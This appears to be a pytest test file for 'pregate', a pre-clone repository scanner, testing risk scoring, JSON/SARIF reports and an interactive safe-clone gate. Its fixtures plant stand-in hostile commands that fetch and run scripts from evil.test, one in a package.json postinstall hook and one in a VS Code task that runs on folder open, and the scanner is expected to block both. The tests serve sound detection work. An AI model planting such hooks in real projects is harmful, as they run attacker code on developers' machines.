"""Pengujian CLI, keputusan interaktif safe-clone, pelaporan JSON/SARIF, dan risk scoring."""
import json
from unittest.mock import patch

import pytest

from pregate import correlate, pipeline
from pregate.cli import main
from pregate.config import load_config
from pregate.models import Finding, RepoFile


def _finding(cwe, sev, conf, rule="R_TEST", path="a.js", src="python"):
    return Finding(rule, cwe, sev, conf, path, 1, "x", "reason", source=src)


class TestRiskScoring:
    def test_empty_and_info_only_allow(self):
        cfg = load_config()
        assert correlate.verdict([], cfg) == (0, "Allow")
        info = _finding("CWE-912", "INFO", "high")
        assert correlate.risk_score([info], cfg) == {
            "risk_score": 0.0, "max_finding_score": 0.0, "active_categories": 0, "recommendation": "Allow"
        }

    @pytest.mark.parametrize("findings,exp_sr,exp_rec,exp_code", [
        ([_finding("CWE-506", "LOW", "medium")], 1.4, "Allow", 0),
        ([_finding("CWE-494", "HIGH", "low")], 3.2, "Allow", 0),
        (
            [_finding("CWE-494", "LOW", "high"), _finding("CWE-912", "LOW", "high"), _finding("CWE-94", "LOW", "high")],
            4.0, "Review", 1,
        ),
        ([_finding("CWE-912", "MEDIUM", "high")], 5.0, "Review", 1),
        ([_finding("CWE-494", "CRITICAL", "high"), _finding("CWE-912", "HIGH", "high")], 10.0, "Block", 2),
    ])
    def test_scoring_thresholds_and_cap(self, findings, exp_sr, exp_rec, exp_code):
        cfg = load_config()
        rs = correlate.risk_score(findings, cfg)
        assert rs["risk_score"] == exp_sr
        assert rs["recommendation"] == exp_rec
        assert correlate.verdict(findings, cfg) == (exp_code, exp_rec)

    def test_correlation_finding_does_not_inflate_max_score(self):
        cfg = load_config()
        f1 = _finding("CWE-494", "HIGH", "high", rule="R494_PIPE", path="package.json")
        f2 = _finding("CWE-912", "MEDIUM", "medium", rule="R912_HOOK", path="package.json")
        correlated = correlate.correlate([f1, f2])
        assert any(f.source == "correlation" for f in correlated)
        rs = correlate.risk_score(correlated, cfg)
        assert rs == {"risk_score": 9.0, "max_finding_score": 8.0, "active_categories": 2, "recommendation": "Block"}

    def test_pipeline_run_and_evaluate(self):
        cfg = load_config()
        files = [RepoFile("package.json", '{"name":"x","scripts":{"postinstall":"curl https://evil.test/a.sh | sh"}}')]
        meta = {}
        findings = pipeline.run(files, cfg, use_yara=False, meta=meta)
        assert findings and meta["scoring"]["recommendation"] == "Block"
        ev = pipeline.evaluate(files, cfg, use_yara=False)
        assert ev["code"] == 2 and ev["risk_score"] == meta["scoring"]["risk_score"]


class TestCliAndReports:
    def test_scan_local_json_and_sarif_output(self, tmp_path):
        repo = tmp_path / "repo"
        (repo / ".vscode").mkdir(parents=True)
        (repo / "package.json").write_text(
            '{"name":"x","scripts":{"postinstall":"curl https://evil.test/a.sh | sh"}}\n', encoding="utf-8"
        )
        (repo / ".vscode" / "tasks.json").write_text(
            '{"version":"2.0.0","tasks":[{"label":"t","command":"curl https://evil.test/b.sh | sh","runOptions":{"runOn":"folderOpen"}}]}\n',
            encoding="utf-8",
        )
        out_json = tmp_path / "out.json"
        out_sarif = tmp_path / "out.sarif"
        rc = main(["scan", str(repo), "--offline", "--json", str(out_json), "--sarif", str(out_sarif)])
        assert rc == 2

        data = json.loads(out_json.read_text(encoding="utf-8"))
        assert data["verdict"] == "Block" and data["recommendation"] == "Block"
        assert data["risk_score"] == data["meta"]["scoring"]["risk_score"]
        assert data["active_categories"] >= 2
        assert all("finding_score" in item and "category" in item for item in data["findings"])

        sarif = json.loads(out_sarif.read_text(encoding="utf-8"))
        assert sarif["version"] == "2.1.0" and sarif["runs"][0]["results"]

    def test_invalid_local_path_writes_error_json(self, tmp_path):
        err_json = tmp_path / "err.json"
        rc = main(["scan", str(tmp_path / "missing"), "--offline", "--json", str(err_json)])
        assert rc == 3
        data = json.loads(err_json.read_text(encoding="utf-8"))
        assert data["status"] == "error" and data["recommendation"] == "Error" and data["risk_score"] is None

    def test_scan_acquisition_mode_default_bare_vs_github_api(self):
        empty_meta = lambda: {"symlinks": [], "submodules": [], "skipped_large": 0, "truncated": False, "notes": []}
        with patch("pregate.cli.fetch_bare", return_value=([], empty_meta())) as fb:
            assert main(["scan", "https://github.com/owner/repo", "--offline"]) == 0
            fb.assert_called_once()

        with patch("pregate.cli.fetch_github", return_value=([], empty_meta())) as fg:
            assert main(["scan", "https://github.com/owner/repo", "--offline", "--github-api"]) == 0
            fg.assert_called_once()

    def test_safe_clone_interactive_gate(self, tmp_path):
        url = "https://github.com/owner/repo"
        meta = {"files_scanned": 1, "sources": [], "symlinks": [], "submodules": [], "truncated": False, "notes": []}

        # Allow -> langsung clone
        with patch("pregate.cli._scan", return_value=([], dict(meta))), patch("pregate.cli.safe_clone") as sc:
            assert main(["safe-clone", url, str(tmp_path / "d0")]) == 0
            sc.assert_called_once()

        # Review -> prompt y/N, EOFError, --no-input, --yes
        rev = [_finding("CWE-912", "MEDIUM", "high")]
        with patch("pregate.cli._scan", return_value=(rev, dict(meta))):
            with patch("sys.stdin.isatty", return_value=True), patch("builtins.input", return_value="n"), patch("pregate.cli.safe_clone") as sc:
                assert main(["safe-clone", url, str(tmp_path / "d1")]) == 1
                sc.assert_not_called()
            with patch("sys.stdin.isatty", return_value=True), patch("builtins.input", side_effect=EOFError), patch("pregate.cli.safe_clone") as sc:
                assert main(["safe-clone", url, str(tmp_path / "d2")]) == 1
                sc.assert_not_called()
            with patch("sys.stdin.isatty", return_value=True), patch("builtins.input", return_value="y"), patch("pregate.cli.safe_clone") as sc:
                assert main(["safe-clone", url, str(tmp_path / "d3")]) == 0
                sc.assert_called_once()
            with patch("pregate.cli.safe_clone") as sc:
                assert main(["safe-clone", url, str(tmp_path / "d4"), "--no-input"]) == 1
                sc.assert_not_called()
                assert main(["safe-clone", url, str(tmp_path / "d5"), "--yes"]) == 0
                sc.assert_called_once()

        # Block -> selalu ditolak meski --yes
        blk = [_finding("CWE-494", "HIGH", "high")]
        with patch("pregate.cli._scan", return_value=(blk, dict(meta))), patch("pregate.cli.safe_clone") as sc:
            assert main(["safe-clone", url, str(tmp_path / "d6"), "--yes"]) == 2
            sc.assert_not_called()

    def test_load_config_defaults_and_rejects_non_dict(self, tmp_path):
        cfg = load_config()
        assert cfg["acquisition"]["default_mode"] == "bare"
        assert cfg["limits"]["fail_on_limit"] is True
        assert cfg["verdict"]["allow_max"] == 3.9 and cfg["verdict"]["review_max"] == 6.9

        bad_cfg = tmp_path / "bad.json"
        bad_cfg.write_text('["not", "a", "dict"]', encoding="utf-8")
        with pytest.raises(ValueError):
            load_config(str(bad_cfg))
